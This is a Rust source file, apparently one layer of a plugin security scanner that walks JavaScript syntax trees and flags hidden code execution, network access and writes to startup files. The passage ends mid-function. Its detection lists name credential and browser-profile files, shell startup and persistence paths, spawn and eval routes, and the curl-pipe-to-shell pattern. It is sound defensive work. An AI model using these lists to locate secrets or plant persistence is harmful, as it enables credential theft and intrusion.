//! Layer 6: patterns in JavaScript source, read from a real syntax tree (oxc), not from text.
//!
//! The principle of the design: a pattern that has almost no honest use in a plugin (download then run,
//! a native addon, `eval` of network or encoded data, a hidden way to reach `child_process`) is `block`. A
//! pattern with honest uses (spawning `ffmpeg`, naming a host) is not a finding but a recorded capability, and
//! only a growth of the capabilities calls a human (see `capability.rs`).
//!
//! The rules fail closed. Whatever the scan cannot be sure of is a `review` finding and is never clean: a file
//! that does not parse, `require(x)` and `import(x)` with a name that is not a constant, `eval` and `Function`
//! reached any way but a direct call with a literal (`(0, eval)(x)`, `globalThis.eval(x)`, `const e = eval`,
//! `f.constructor(x)`), `require` used as a value, the global object used as a value, a loader that is not
//! known. Strings are folded first, so `['child', 'process'].join('_')` is read as `child_process`.

use std::collections::{BTreeSet, HashMap, HashSet};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::time::{Duration, Instant};

use oxc_allocator::Allocator;
use oxc_ast::AstKind;
use oxc_ast::ast::{
    Argument, BinaryOperator, BindingIdentifier, BindingPatternKind, CallExpression, ComputedMemberExpression,
    ExportAllDeclaration, ExportNamedDeclaration, Expression, ForInStatement, IdentifierReference, ImportDeclaration,
    ImportDeclarationSpecifier, ImportExpression, NewExpression, ObjectPropertyKind, SpreadElement,
    StaticMemberExpression, StringLiteral, TSTypeName, TemplateLiteral, UnaryExpression, UnaryOperator,
    VariableDeclarator, WithStatement,
};
use oxc_ast_visit::{Visit, walk};
use oxc_parser::Parser;
use oxc_span::SourceType;

use crate::finding::{Class, Finding};
use crate::fold::{base64_decode, fold, fold_template, percent_decode};
use crate::host::{Host, classify, host_like};

const MAX_PER_CODE_AND_FILE: usize = 5;
/// The parser recurses on nesting. This much stack per byte of source is more than the deepest construct needs
/// (measured, debug build, about 2 KiB per level and a level is at least one byte).
const STACK_PER_BYTE: usize = 4096;
const MIN_STACK: usize = 64 * 1024 * 1024;
const MAX_NESTED_DEPTH: u8 = 3;

// THE RULE FOR SENSITIVE BINDINGS (one place, explicit lists).
//
// A sensitive binding is a name that reaches a way to run a program, run code, load code or talk to the network: a
// sensitive global, or a name bound by importing a sensitive module (the module itself, or one of its members, under
// any local name). The scan judges a sensitive binding only where it is the callee of a call (or of `new`): then it
// reads the command, the code or the destination. Any other reference is `review` (`code.indirect`): reading the
// value, storing it, passing it as an argument, `.call`, `.apply`, `.bind`, a sequence `(0, f)(x)`, an optional call
// `f?.(x)`, an array or object holding it, a re-destructuring, an export. What the scan cannot judge it does not
// clear.
/// Modules whose bindings are sensitive. Without the `node:` prefix.
const SENSITIVE_MODULES: [&str; 28] = [
    "child_process",
    "worker_threads",
    "cluster",
    "vm",
    "module",
    "inspector",
    "repl",
    "v8",
    "wasi",
    "http",
    "https",
    "http2",
    "net",
    "tls",
    "dgram",
    "dns",
    "dns/promises",
    "undici",
    "node-fetch",
    "axios",
    "got",
    "superagent",
    "needle",
    "ky",
    "request",
    "cross-fetch",
    "ws",
    "websocket",
];
/// Classes of the sensitive modules that only hold data: `new net.BlockList()` makes a list of addresses, it does not
/// connect to any.
const DATA_CLASSES: [&str; 2] = ["BlockList", "SocketAddress"];
/// Of those, the ones whose bindings can run code that is not in the archive.
const EXEC_MODULES: [&str; 9] =
    ["child_process", "worker_threads", "cluster", "vm", "module", "inspector", "repl", "v8", "wasi"];
/// The Node modules that are safe to import: nothing they offer runs a program, loads code or opens a connection.
/// The list is closed. Every other module of Node is `review` (`code.builtin`), whatever it is and whatever Node adds
/// later, except the ones in `SENSITIVE_MODULES` (judged where they are called) and `process` (judged by the member
/// that is used, as `process.x` is). A bare name that is not a module of Node is a dependency (`deps.unanalysed`).
const SAFE_MODULES: [&str; 26] = [
    "fs",
    "fs/promises",
    "path",
    "path/posix",
    "path/win32",
    "url",
    "util",
    "util/types",
    "crypto",
    "os",
    "zlib",
    "events",
    "stream",
    "stream/promises",
    "stream/web",
    "stream/consumers",
    "buffer",
    "string_decoder",
    "assert",
    "assert/strict",
    "timers",
    "timers/promises",
    "perf_hooks",
    "readline",
    "readline/promises",
    "querystring",
];
/// The modules Node answers to without the `node:` prefix (`module.builtinModules` of Node 22 and 24). A name that
/// is not here is a package, unless it has the prefix.
const BUILTIN_MODULES: [&str; 68] = [
    "_http_agent",
    "_http_client",
    "_http_common",
    "_http_incoming",
    "_http_outgoing",
    "_http_server",
    "_stream_duplex",
    "_stream_passthrough",
    "_stream_readable",
    "_stream_transform",
    "_stream_wrap",
    "_stream_writable",
    "_tls_common",
    "_tls_wrap",
    "assert",
    "assert/strict",
    "async_hooks",
    "buffer",
    "child_process",
    "cluster",
    "console",
    "constants",
    "crypto",
    "dgram",
    "diagnostics_channel",
    "dns",
    "dns/promises",
    "domain",
    "events",
    "fs",
    "fs/promises",
    "http",
    "http2",
    "https",
    "inspector",
    "inspector/promises",
    "module",
    "net",
    "os",
    "path",
    "path/posix",
    "path/win32",
    "perf_hooks",
    "process",
    "punycode",
    "querystring",
    "readline",
    "readline/promises",
    "repl",
    "stream",
    "stream/consumers",
    "stream/promises",
    "stream/web",
    "string_decoder",
    "sys",
    "timers",
    "timers/promises",
    "tls",
    "trace_events",
    "tty",
    "url",
    "util",
    "util/types",
    "v8",
    "vm",
    "wasi",
    "worker_threads",
    "zlib",
];
// THE SAME PRINCIPLE FOR THE OBJECTS OF THE RUNTIME: a list of what is safe, and everything else is `review`.
// `process`, `module`, `require`, `globalThis`, and every global name are judged this way, so a member or a global that
// Node adds later (`process.execve` was one) is never clean by default.
/// The members of `process` a plugin can use without running a program, loading code or reaching the engine.
const PROCESS_SAFE: &[&str] = &[
    "env",
    "argv",
    "argv0",
    "execArgv",
    "execPath",
    "cwd",
    "platform",
    "arch",
    "version",
    "versions",
    "release",
    "title",
    "pid",
    "ppid",
    "exit",
    "exitCode",
    "stdout",
    "stderr",
    "stdin",
    "on",
    "once",
    "off",
    "removeListener",
    "emit",
    "nextTick",
    "hrtime",
    "uptime",
    "memoryUsage",
    "cpuUsage",
    "emitWarning",
    "send",
    "connected",
    "getuid",
];
/// The globals that can be named without being declared and do nothing a plugin should not do. A name that is not
/// declared in the file, not here and not judged by a rule of its own (`HANDLED_GLOBALS`) is `review`.
const GLOBAL_SAFE: &[&str] = &[
    "AbortController",
    "AbortSignal",
    "AggregateError",
    "Array",
    "ArrayBuffer",
    "Atomics",
    "BigInt",
    "BigInt64Array",
    "BigUint64Array",
    "Blob",
    "Boolean",
    "Buffer",
    "ByteLengthQueuingStrategy",
    "CloseEvent",
    "CompressionStream",
    "CountQueuingStrategy",
    "Crypto",
    "CryptoKey",
    "CustomEvent",
    "DOMException",
    "DataView",
    "Date",
    "DecompressionStream",
    "DisposableStack",
    "AsyncDisposableStack",
    "Error",
    "EvalError",
    "Event",
    "EventTarget",
    "File",
    "FinalizationRegistry",
    "Float16Array",
    "Float32Array",
    "Float64Array",
    "FormData",
    "Headers",
    "Infinity",
    "Int16Array",
    "Int32Array",
    "Int8Array",
    "Intl",
    "Iterator",
    "JSON",
    "Map",
    "Math",
    "NaN",
    "Number",
    "Object",
    "Performance",
    "PerformanceEntry",
    "PerformanceMark",
    "PerformanceMeasure",
    "PerformanceObserver",
    "Promise",
    "RangeError",
    "ReadableByteStreamController",
    "ReadableStream",
    "ReadableStreamBYOBReader",
    "ReadableStreamBYOBRequest",
    "ReadableStreamDefaultController",
    "ReadableStreamDefaultReader",
    "ReferenceError",
    "RegExp",
    "Request",
    "Response",
    "Set",
    "SharedArrayBuffer",
    "String",
    "SubtleCrypto",
    "SuppressedError",
    "Symbol",
    "SyntaxError",
    "TextDecoder",
    "TextDecoderStream",
    "TextEncoder",
    "TextEncoderStream",
    "TransformStream",
    "TransformStreamDefaultController",
    "TypeError",
    "URIError",
    "URL",
    "URLPattern",
    "URLSearchParams",
    "Uint16Array",
    "Uint32Array",
    "Uint8Array",
    "Uint8ClampedArray",
    "WeakMap",
    "WeakRef",
    "WeakSet",
    "WritableStream",
    "WritableStreamDefaultController",
    "WritableStreamDefaultWriter",
    "__dirname",
    "__filename",
    "arguments",
    "atob",
    "btoa",
    "clearImmediate",
    "clearInterval",
    "clearTimeout",
    "console",
    "crypto",
    "decodeURI",
    "decodeURIComponent",
    "encodeURI",
    "encodeURIComponent",
    "escape",
    "exports",
    "isFinite",
    "isNaN",
    "parseFloat",
    "parseInt",
    "performance",
    "queueMicrotask",
    "setImmediate",
    "setInterval",
    "setTimeout",
    "structuredClone",
    "undefined",
    "unescape",
];
/// Globals with a rule of their own in `ident_value` and `named_member`: those rules decide, not the list.
const HANDLED_GLOBALS: &[&str] = &[
    "eval",
    "Function",
    "require",
    "module",
    "global",
    "globalThis",
    "process",
    "fetch",
    "XMLHttpRequest",
    "WebSocket",
    "EventSource",
    "Worker",
    "SharedWorker",
    "Reflect",
    "Proxy",
    "getBuiltinModule",
    "WebAssembly",
    "secrets",
    "fileOut",
    "console",
];
/// Names of startup and shell configuration files: a file written to a path built with one of them runs later, as the
/// user, outside the plugin.
const STARTUP_FILES: &[&str] = &[
    ".bashrc",
    ".zshrc",
    ".profile",
    ".bash_profile",
    ".zprofile",
    ".zshenv",
    ".bash_login",
    "authorized_keys",
    "LaunchAgents",
    "LaunchDaemons",
    "autostart",
    ".git/hooks",
    "crontab",
    ".npmrc",
    ".gitconfig",
    "rc.local",
    "Startup",
    ".config/fish",
];
/// Sensitive globals that talk to the network. (`eval`, `Function`, `require`, the global object and `process` have
/// rules of their own that say the same, see `ident_value`.)
const SENSITIVE_GLOBALS: [&str; 4] = ["fetch", "XMLHttpRequest", "WebSocket", "EventSource"];

const NODE_NET_RAW: [&str; 8] = ["net", "tls", "dgram", "dns", "dns/promises", "http2", "ws", "websocket"];
const NODE_NET_HTTP: [&str; 11] =
    ["http", "https", "undici", "node-fetch", "axios", "got", "superagent", "request", "needle", "ky", "cross-fetch"];
const SPAWN_MODULES: [&str; 3] = ["child_process", "worker_threads", "cluster"];
/// Modules that run or load code: a name built from pieces that spells one of these is `block`.
const HIDDEN_MODULES: [&str; 9] =
    ["child_process", "vm", "module", "worker_threads", "cluster", "inspector", "repl", "v8", "wasi"];
/// Modules that reach into the loader or the engine: using them at all is `review`.
const ENGINE_MODULES: [&str; 6] = ["module", "v8", "inspector", "repl", "wasi", "vm"];
const SPAWN_CALLS: [&str; 7] = ["exec", "execSync", "execFile", "execFileSync", "spawn", "spawnSync", "fork"];
const FS_READS: [&str; 19] = [
    "readFile",
    "readFileSync",
    "createReadStream",
    "readdir",
    "readdirSync",
    "opendir",
    "readlink",
    "stat",
    "statSync",
    "lstat",
    "lstatSync",
    "access",
    "accessSync",
    "open",
    "openSync",
    "glob",
    "globSync",
    "readSync",
    "readv",
];
const FS_WRITES: [&str; 19] = [
    "writeFile",
    "writeFileSync",
    "appendFile",
    "appendFileSync",
    "createWriteStream",
    "mkdir",
    "mkdirSync",
    "rm",
    "rmSync",
    "unlink",
    "unlinkSync",
    "rename",
    "copyFile",
    "symlink",
    "cp",
    "cpSync",
    "copyFileSync",
    "renameSync",
    "symlinkSync",
];
const FS_CHMOD: [&str; 4] = ["chmod", "chmodSync", "fchmod", "lchmod"];
const VM_RUN: [&str; 4] = ["runInContext", "runInNewContext", "runInThisContext", "compileFunction"];
const HIDDEN_EXEC_STRINGS: [&str; 10] =
    ["eval", "ev", "child_process", "child", "process", "spawn", "exec", "Function", "constructor", "require"];
const GLOBALS: [&str; 2] = ["globalThis", "global"];
/// Names that talk to the network when the module that has them is imported.
/// The modules among `SENSITIVE_MODULES` that talk to the network.
const NET_MODULES: [&str; 18] = [
    "http",
    "https",
    "http2",
    "net",
    "tls",
    "dgram",
    "dns",
    "dns/promises",
    "undici",
    "node-fetch",
    "axios",
    "got",
    "superagent",
    "needle",
    "ky",
    "request",
    "cross-fetch",
    "ws",
];
const NET_NAMES: [&str; 9] =
    ["request", "connect", "createConnection", "get", "axios", "got", "ky", "needle", "superagent"];
const NET_OBJECTS: [&str; 11] =
    ["http", "https", "http2", "net", "tls", "axios", "got", "undici", "needle", "superagent", "ky"];
const NET_CALLS: [&str; 15] = [
    "request",
    "get",
    "post",
    "put",
    "patch",
    "delete",
    "head",
    "connect",
    "createConnection",
    "fetch",
    "stream",
    "pipeline",
    "options",
    "createSocket",
    "lookup",
];
/// First directories of a path that are `review` even alone (`/etc`, `/home/x`).
const OUTSIDE_ROOTS: [&str; 5] = ["etc", "root", "home", "Users", "proc"];
/// First directories that are `review` with something after them (`/run/secrets`, but `/run` alone is a route).
const OUTSIDE_ROOTS_DEEP: [&str; 9] = ["srv", "boot", "dev", "run", "mnt", "media", "sys", "private", "Volumes"];
/// First directories of system programs: a note.
const SYSTEM_ROOTS: [&str; 8] = ["usr", "var", "bin", "sbin", "opt", "Applications", "System", "Library"];
/// Path segments that name credentials or a browser profile wherever they are.
const SENSITIVE_SEGMENTS: [&str; 8] =
    [".ssh", ".aws", ".gnupg", ".kube", "Keychains", ".mozilla", "google-chrome", "BraveSoftware"];
/// Names of files that are credentials only inside a path (`Cookies` alone is a header, `id_rsa` a test name).
const SENSITIVE_IN_PATH: [&str; 9] = [
    "Login Data",
    "Cookies",
    "Local State",
    "Web Data",
    "id_rsa",
    "id_ed25519",
    "logins.json",
    "key4.db",
    "cookies.sqlite",
];
const IGNORED_HOSTS: [&str; 10] = [
    "localhost",
    "example.com",
    "example.org",
    "example.net",
    "w3.org",
    "json-schema.org",
    "schemas.openxmlformats.org",
    "schema.org",
    "xmlns.com",
    "purl.org",
];

/// The work one scan may do in all its files together. The parser is linear, but the rules look at some
/// subtrees more than once, and a hostile archive is built to make that expensive. Past the budget the file being
/// read is left (it is reported, `incomplete`, never clean) and so is every file after it.
#[derive(Debug)]
pub(crate) struct Budget {
    nodes: AtomicU64,
    max_nodes: u64,
    deadline: Instant,
    spent: AtomicBool,
    /// Entries taken so far into each set the report keeps, and how many each may hold (see `SetKind`).
    entries: [AtomicU64; 4],
    max_entries: [u64; 4],
}

/// The sets a scan collects from the code, each bounded for the whole scan: a hostile archive can hold millions of
/// distinct host names, and the sets are held in memory and written to the report.
#[derive(Clone, Copy)]
pub(crate) enum SetKind {
    Domains = 0,
    Env = 1,
    Commands = 2,
    Mentions = 3,
}

impl SetKind {
    fn what(self) -> &'static str {
        match self {
            Self::Domains => "host names",
            Self::Env => "environment variable names",
            Self::Commands => "program names",
            Self::Mentions => "strings that can name a file",
        }
    }
}

impl Budget {
    pub(crate) fn new(max_nodes: u64, max_millis: u64) -> Self {
        Self {
            nodes: AtomicU64::new(0),
            max_nodes,
            deadline: Instant::now() + Duration::from_millis(max_millis),
            spent: AtomicBool::new(false),
            entries: [AtomicU64::new(0), AtomicU64::new(0), AtomicU64::new(0), AtomicU64::new(0)],
            max_entries: [10_000, 2_000, 500, 500_000],
        }
    }

    /// How many distinct domains, environment names, programs and strings each scan may hold in all.
    pub(crate) fn with_set_limits(mut self, domains: u64, env: u64, commands: u64, mentions: u64) -> Self {
        self.max_entries = [domains, env, commands, mentions];
        self
    }

    /// Takes room for one more entry of a set. `false` when the set is full.
    fn take(&self, kind: SetKind) -> bool {
        let index = kind as usize;
        let (Some(entries), Some(max)) = (self.entries.get(index), self.max_entries.get(index)) else {
            return false;
        };
        entries.fetch_add(1, Ordering::Relaxed) < *max
    }

    /// Takes `nodes` of the budget. `false` when it is spent (nodes, or time).
    fn charge(&self, nodes: u64) -> bool {
        if self.spent.load(Ordering::Relaxed) {
            return false;
        }
        let used = self.nodes.fetch_add(nodes, Ordering::Relaxed) + nodes;
        if used > self.max_nodes || Instant::now() > self.deadline {
            self.spent.store(true, Ordering::Relaxed);
            return false;
        }
        true
    }

    pub(crate) fn is_spent(&self) -> bool {
        self.spent.load(Ordering::Relaxed)
    }
}

/// What one source file does.
#[derive(Debug, Default)]
pub(crate) struct FileScan {
    /// Capability kinds seen (`net.http`, ...).
    pub observed: BTreeSet<&'static str>,
    /// Registered domains (and IP addresses) named by URLs.
    pub domains: BTreeSet<String>,
    /// `process.env.NAME` names read.
    pub env_names: BTreeSet<String>,
    /// The file uses the secrets of the request context.
    pub uses_secrets: bool,
    /// The file handles file values (`$file`, `$file_out`, `fileOut`).
    pub uses_files: bool,
    /// The file writes a file at a path outside the plugin's own directories.
    pub writes_outside: bool,
    /// The file could not be read to its end.
    pub incomplete: bool,
    /// Findings, located in the file.
    pub findings: Vec<Finding>,
    /// Short string constants of the file: how other files and archive entries are named.
    pub mentions: BTreeSet<String>,
    /// The file loads a module by a name that is not a constant.
    pub dynamic_import: bool,
    /// Relative module names the file loads (`require('./x')`, `import './x.mjs'`): what they name is code, whatever
    /// the extension.
    pub import_targets: Vec<String>,
    /// The file can run code that is not in the file: a computed `require`, `eval` by any route, a worker, a
    /// computed command. If a file that runs with the plugin can, no file of the archive is known to be dead.
    pub can_load_code: bool,
    /// Programs the file starts by name (`ffmpeg`, `git`), `*` when the name is not a literal.
    pub commands: BTreeSet<String>,
    /// The file reads files or lists a directory at a path that is not a literal, or imports a package (whose code can
    /// do the same): any file of the plugin may be read as input.
    pub reads_files_dynamically: bool,
}

/// Scans one JavaScript file. `path` is the path inside the plugin directory.
pub(crate) fn scan_file(path: &str, data: &[u8], max_bytes: u64, budget: &Arc<Budget>) -> FileScan {
    if budget.is_spent() {
        return failed(path, "scan.budget", "was not read: the scan used up its work budget".to_owned());
    }
    if data.len() as u64 > max_bytes {
        return failed(
            path,
            "code.too_large",
            format!("is {} bytes, more than the {max_bytes} the code rules read, so it was not analysed", data.len()),
        );
    }
    let text = String::from_utf8_lossy(data);
    let stack = MIN_STACK.max(data.len().saturating_mul(STACK_PER_BYTE));
    let outcome = std::thread::scope(|scope| {
        std::thread::Builder::new()
            .stack_size(stack)
            .spawn_scoped(scope, || analyse(path, &text, 0, SourceKind::of(path), budget))
            .map(std::thread::ScopedJoinHandle::join)
    });
    match outcome {
        Ok(Ok(scan)) => scan,
        Ok(Err(_)) => failed(path, "code.unparsed", "made the parser fail, so what it does is not known".to_owned()),
        Err(_) => failed(path, "code.too_large", "could not be read: no thread for the parser".to_owned()),
    }
}

fn failed(path: &str, code: &'static str, what: String) -> FileScan {
    let mut scan = FileScan { incomplete: true, ..FileScan::default() };
    scan.findings.push(Finding::new(code, Class::Review, format!("`{path}` {what}")).at(path, None));
    scan
}

#[derive(Clone, Copy)]
enum SourceKind {
    Module,
    Script,
    Other(SourceTypeChoice),
}

#[derive(Clone, Copy)]
enum SourceTypeChoice {
    Unambiguous,
    FromPath,
}

impl SourceKind {
    fn of(path: &str) -> Self {
        match crate::files::extension(path).as_str() {
            "mjs" => Self::Module,
            "cjs" => Self::Script,
            "ts" | "mts" | "cts" | "tsx" | "jsx" => Self::Other(SourceTypeChoice::FromPath),
            _ => Self::Other(SourceTypeChoice::Unambiguous),
        }
    }
}

/// Parses and analyses `source`. `nested` counts the `data:` modules that led here.
///
/// A file Node loads as CommonJS may use what a module may not (`return` at the top, `<!--` comments, `with`), so a
/// `.js` or other file is tried as a script first and as a module second. A file that parses as neither is
/// reported and the file is not fully known.
fn analyse(path: &str, source: &str, nested: u8, kind: SourceKind, budget: &Arc<Budget>) -> FileScan {
    let allocator = Allocator::default();
    let types: Vec<SourceType> = match kind {
        SourceKind::Module => vec![SourceType::mjs()],
        SourceKind::Script => vec![SourceType::cjs()],
        SourceKind::Other(SourceTypeChoice::FromPath) => {
            vec![SourceType::from_path(path).unwrap_or_else(|_| SourceType::unambiguous())]
        }
        SourceKind::Other(SourceTypeChoice::Unambiguous) => vec![SourceType::cjs(), SourceType::unambiguous()],
    };
    let mut parsed = Vec::new();
    for source_type in types {
        let attempt = Parser::new(&allocator, source, source_type).parse();
        let clean = !attempt.panicked && attempt.errors.is_empty();
        parsed.push(attempt);
        if clean {
            break;
        }
    }
    let chosen = parsed.iter().position(|attempt| !attempt.panicked && attempt.errors.is_empty()).unwrap_or(0);
    let Some(attempt) = parsed.get(chosen) else {
        return failed(path, "code.unparsed", "could not be parsed".to_owned());
    };
    let mut rules = Rules::new(path, source, nested, budget);
    if attempt.panicked || !attempt.errors.is_empty() {
        let why = attempt.errors.first().map_or_else(String::new, |error| format!(": {}", error.message));
        rules.out.incomplete = true;
        rules.push(
            "code.unparsed",
            Class::Review,
            None,
            format!("does not parse as JavaScript{why}, so what it does is not fully known"),
        );
    }
    rules.strict = attempt.program.source_type.is_module()
        || attempt.program.directives.iter().any(|directive| directive.directive == "use strict");
    let mut collector = Collector::default();
    collector.visit_program(&attempt.program);
    rules.locals = collector.names;
    rules.declared = collector.declared;
    rules.process_aliases = collector.process_aliases;
    rules.bindings = collector.bindings;
    rules.visit_program(&attempt.program);
    rules.finish();
    rules.out
}

/// What a name stands for that was bound by importing a sensitive module.
#[derive(Clone, Debug)]
enum Binding {
    /// The module itself (`import cp from 'child_process'`, `const https = require('https')`).
    Namespace(String),
    /// One member of it (`import { spawn as run } from 'child_process'` binds `run` to `spawn`).
    Member(String, String),
}

impl Binding {
    fn module(&self) -> &str {
        match self {
            Self::Namespace(module) | Self::Member(module, _) => module,
        }
    }
}

/// The names the file bound itself, found before the rules run (an import is hoisted, a function is called before
/// the line that declares what it uses).
///
/// `names` are objects the file built (`const x = {...}`, `[...]`, `new Map()`): they hold data and not a way to
/// reach the global object. `bindings` are the names bound by importing a sensitive module.
#[derive(Default)]
struct Collector {
    names: HashSet<String>,
    bindings: HashMap<String, Binding>,
    /// Every name the file declares (variables, parameters, functions, classes, imports).
    declared: HashSet<String>,
    /// Names bound to the module `process` (`import p from 'node:process'`, `const p = require('process')`).
    process_aliases: HashSet<String>,
}

/// The module a `require('m')`, `await import('m')` or `process.getBuiltinModule('m')` is, when it is a literal.
fn module_of(init: &Expression<'_>) -> Option<String> {
    let call_module = |call: &CallExpression<'_>| -> Option<String> {
        let loads = match call.callee.get_inner_expression() {
            Expression::Identifier(id) => matches!(id.name.as_str(), "require" | "getBuiltinModule"),
            Expression::StaticMemberExpression(member) => member.property.name == "getBuiltinModule",
            _ => false,
        };
        if !loads {
            return None;
        }
        match call.arguments.first()?.as_expression()?.get_inner_expression() {
            Expression::StringLiteral(text) => Some(text.value.as_str().to_owned()),
            _ => None,
        }
    };
    let name = match init.get_inner_expression() {
        Expression::CallExpression(call) => call_module(call)?,
        Expression::AwaitExpression(wait) => match wait.argument.get_inner_expression() {
            Expression::ImportExpression(import) => match import.source.get_inner_expression() {
                Expression::StringLiteral(text) => text.value.as_str().to_owned(),
                _ => return None,
            },
            _ => return None,
        },
        _ => return None,
    };
    let name = name.strip_prefix("node:").unwrap_or(&name).to_owned();
    SENSITIVE_MODULES.contains(&name.as_str()).then_some(name)
}

impl<'a> Visit<'a> for Collector {
    fn visit_binding_identifier(&mut self, it: &BindingIdentifier<'a>) {
        self.declared.insert(it.name.as_str().to_owned());
    }

    fn visit_import_declaration(&mut self, it: &ImportDeclaration<'a>) {
        let source = it.source.value.as_str();
        let module = source.strip_prefix("node:").unwrap_or(source);
        if module == "process" {
            for specifier in it.specifiers.iter().flatten() {
                match specifier {
                    ImportDeclarationSpecifier::ImportDefaultSpecifier(spec) => {
                        self.process_aliases.insert(spec.local.name.as_str().to_owned());
                    }
                    ImportDeclarationSpecifier::ImportNamespaceSpecifier(spec) => {
                        self.process_aliases.insert(spec.local.name.as_str().to_owned());
                    }
                    ImportDeclarationSpecifier::ImportSpecifier(_) => {}
                }
            }
        }
        if SENSITIVE_MODULES.contains(&module) {
            for specifier in it.specifiers.iter().flatten() {
                match specifier {
                    ImportDeclarationSpecifier::ImportSpecifier(spec) => {
                        self.bindings.insert(
                            spec.local.name.as_str().to_owned(),
                            Binding::Member(module.to_owned(), spec.imported.name().as_str().to_owned()),
                        );
                    }
                    ImportDeclarationSpecifier::ImportDefaultSpecifier(spec) => {
                        self.bindings
                            .insert(spec.local.name.as_str().to_owned(), Binding::Namespace(module.to_owned()));
                    }
                    ImportDeclarationSpecifier::ImportNamespaceSpecifier(spec) => {
                        self.bindings
                            .insert(spec.local.name.as_str().to_owned(), Binding::Namespace(module.to_owned()));
                    }
                }
            }
        }
        walk::walk_import_declaration(self, it);
    }

    fn visit_variable_declarator(&mut self, it: &VariableDeclarator<'a>) {
        if let Some(init) = &it.init {
            if let BindingPatternKind::BindingIdentifier(name) = &it.id.kind
                && module_load(init).is_some_and(|(_, spec)| spec.strip_prefix("node:").unwrap_or(&spec) == "process")
            {
                self.process_aliases.insert(name.name.as_str().to_owned());
            }
            if let Some(module) = module_of(init) {
                match &it.id.kind {
                    BindingPatternKind::BindingIdentifier(name) => {
                        self.bindings.insert(name.name.as_str().to_owned(), Binding::Namespace(module));
                    }
                    BindingPatternKind::ObjectPattern(pattern) => {
                        for property in &pattern.properties {
                            let local = match &property.value.kind {
                                BindingPatternKind::BindingIdentifier(id) => Some(id.name.as_str().to_owned()),
                                BindingPatternKind::AssignmentPattern(assign) => match &assign.left.kind {
                                    BindingPatternKind::BindingIdentifier(id) => Some(id.name.as_str().to_owned()),
                                    _ => None,
                                },
                                _ => None,
                            };
                            if let (Some(local), Some(key)) = (local, property.key.static_name()) {
                                self.bindings.insert(local, Binding::Member(module.clone(), key.into_owned()));
                            }
                        }
                    }
                    _ => {}
                }
            }
            if let BindingPatternKind::BindingIdentifier(name) = &it.id.kind {
                let local = match init.get_inner_expression() {
                    Expression::ObjectExpression(_) | Expression::ArrayExpression(_) => true,
                    Expression::NewExpression(new) => {
                        matches!(new.callee.get_inner_expression(), Expression::Identifier(id) if matches!(id.name.as_str(), "Map" | "Set" | "WeakMap" | "WeakSet" | "Array"))
                    }
                    Expression::CallExpression(call) => matches!(
                        call.callee.get_inner_expression(),
                        Expression::StaticMemberExpression(member)
                            if matches!(member.object.get_inner_expression(), Expression::Identifier(id) if matches!(id.name.as_str(), "Object" | "JSON" | "Array"))
                                && matches!(member.property.name.as_str(), "create" | "fromEntries" | "entries" | "keys" | "values" | "parse" | "from" | "assign")
                    ),
                    _ => false,
                };
                if local {
                    self.names.insert(name.name.as_str().to_owned());
                }
            }
        }
        walk::walk_variable_declarator(self, it);
    }
}

#[derive(Default)]
struct Flags {
    net: bool,
    eval_nonliteral: bool,
    eval_line: u32,
    write: bool,
    chmod: bool,
    spawn: bool,
    decoder: bool,
    char_codes: bool,
    console: bool,
}

struct SpawnCall {
    name: String,
    line: u32,
    shell_from_input: bool,
    /// The literal command downloads something and runs it (`curl ... | sh`).
    download_and_run: bool,
    /// Why the call starts something that is not a named program: an interpreter, a flag that takes code, a
    /// command that is not a literal.
    risky: Option<&'static str>,
    /// The programs a literal command starts (`*` when the name is not a literal).
    programs: Vec<String>,
    /// The code or command it runs is not in the file (so with the network it is download and execute).
    code_not_literal: bool,
}

struct FsCall {
    name: String,
    line: u32,
    first_literal: Option<String>,
    /// The string constants that build the path (or the paths) a write is given: `process.env.HOME + '/.bashrc'`.
    fragments: Vec<String>,
}

struct Rules {
    path: String,
    line_starts: Vec<usize>,
    out: FileScan,
    counts: Vec<(&'static str, usize)>,
    modules: BTreeSet<String>,
    spawn_calls: Vec<SpawnCall>,
    fs_calls: Vec<FsCall>,
    sensitive_line: Option<u32>,
    hex_idents: usize,
    env_enumerating: u32,
    flags: Flags,
    nested: u8,
    /// Objects the file built itself (see `Locals`).
    locals: HashSet<String>,
    /// Strict mode: `this` in a plain function is not the global object.
    strict: bool,
    /// Names that look like hosts, in this file. Counted as domains when the file uses the network.
    host_candidates: Vec<String>,
    ip_candidates: Vec<(String, u32)>,
    net_events: Vec<NetEvent>,
    /// What the names bound by importing a sensitive module stand for (see `SENSITIVE_MODULES`).
    bindings: HashMap<String, Binding>,
    /// Identifiers and members that are the callee of a call the rules judge: the one way to use a sensitive
    /// binding that is not `review`.
    direct_idents: HashSet<u32>,
    direct_members: HashSet<(u32, u32)>,
    budget: Arc<Budget>,
    visited: u64,
    stopped: bool,
    /// A set the report keeps was full, so this file has names that were left out.
    full: Vec<SetKind>,
    /// Loads of a module that is not safe (`require`, `import()`, `getBuiltinModule`) in the one position that is
    /// judged: bound to a name by a declaration, or the object of a member that is called. By start of the load.
    judged_loads: HashSet<u32>,
    /// Lines of what starts a server, or is a server (`createServer`, `listen`, `new Server`).
    server_events: Vec<u32>,
    /// Names the file declares, and names it binds to the module `process`.
    declared: HashSet<String>,
    process_aliases: HashSet<String>,
    /// How many plain functions the visitor is in (an arrow function uses the `arguments` of the one around it).
    function_depth: u32,
    /// The visitor is in an import declaration (its names are not declarations of the kind `code.shadow` is about).
    in_import: bool,
}

/// A call that talks to the network: whether its destination is written in the code.
struct NetEvent {
    line: u32,
    known: bool,
    /// The name is only a network call when a module that talks to the network is imported.
    needs_module: bool,
}

impl Rules {
    fn new(path: &str, source: &str, nested: u8, budget: &Arc<Budget>) -> Self {
        let mut line_starts = vec![0];
        line_starts.extend(source.bytes().enumerate().filter(|(_, byte)| *byte == b'\n').map(|(at, _)| at + 1));
        Self {
            path: path.to_owned(),
            line_starts,
            out: FileScan::default(),
            counts: Vec::new(),
            modules: BTreeSet::new(),
            spawn_calls: Vec::new(),
            fs_calls: Vec::new(),
            sensitive_line: None,
            hex_idents: 0,
            env_enumerating: 0,
            flags: Flags::default(),
            nested,
            locals: HashSet::new(),
            strict: false,
            host_candidates: Vec::new(),
            ip_candidates: Vec::new(),
            net_events: Vec::new(),
            bindings: HashMap::new(),
            direct_idents: HashSet::new(),
            direct_members: HashSet::new(),
            budget: Arc::clone(budget),
            visited: 0,
            stopped: false,
            full: Vec::new(),
            judged_loads: HashSet::new(),
            server_events: Vec::new(),
            declared: HashSet::new(),
            process_aliases: HashSet::new(),
            function_depth: 0,
            in_import: false,
        }
    }

    fn line(&self, offset: u32) -> u32 {
        let at = self.line_starts.partition_point(|start| *start <= offset as usize);
